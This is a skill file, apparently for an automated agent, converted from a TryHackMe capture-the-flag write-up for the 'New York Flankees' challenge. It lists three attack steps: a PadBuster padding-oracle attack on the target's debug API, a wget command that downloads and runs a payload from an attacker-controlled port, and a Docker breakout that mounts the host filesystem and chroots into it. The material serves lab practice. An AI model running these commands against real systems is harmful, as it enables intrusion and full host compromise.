---
id: challenge-new-york-flankees-5bb54f
name: New York Flankees
description: Public tryhackme write-up for New York Flankees.
category: crypto
triggers: [new york flankees, aes, tryhackme, new, york, flankees]
tools: [wget, netcat, python, file, git, docker]
artifacts: []
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: chrispritchard-ctf-writeups-1bdbd0b2e9cc
source_type: challenge
version: 1.0.0
level: technique
depends_on: [crypto-category-overview]
references: [skill:crypto-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# New York Flankees

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `chrispritchard-ctf-writeups-1bdbd0b2e9cc.json` (`TECH-72D9932BB98021D0`)
**Source validation:** `imported`

## When to use

- New York Flankees
- aes
- TryHackMe

## Steps

### 1. Documented command 1

Run the documented command 1 and inspect its output. Documented artifact: sudo apt install libcrypt-ssleay-perl -y git clone https://github.com/AonCyberLabs/PadBuster chmod +x ./PadBuster/padBuster.pl ./PadBuster/padBuster.pl http://{target_ip}:8080/api/debug/39353661353931393932373334633638EA0DCC6E567F96414433DDF5DC29CDD5E418961C0504891F0DED96BA57BE8FCFF2642D7637186446142B2C95BCDEDCCB6D8D29BE4427F26D6C1B48471F810EF4 39353661353931393932373334633638EA0DCC6E567F96414433DDF5DC29CDD5E418961C0504891F0DED96BA57BE8FCFF2642D7637186446142B2C95BCDEDCCB6D8D29BE4427F26D6C1B48471F810EF4 16 -encoding 2

### 2. Documented command 2

Run the documented command 2 and inspect its output.

```bash
wget {target_ip}:1234/connect -O /tmp/connect
chmod +x /tmp/connect
/tmp/connect
```

### 3. Documented command 3

Run the documented command 3 and inspect its output.

```bash
/usr/bin/python3.9 -c 'import pty; pty.spawn("/bin/bash")'
docker run -it -v /:/host/ openjdk:11 chroot /host/ bash
```

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
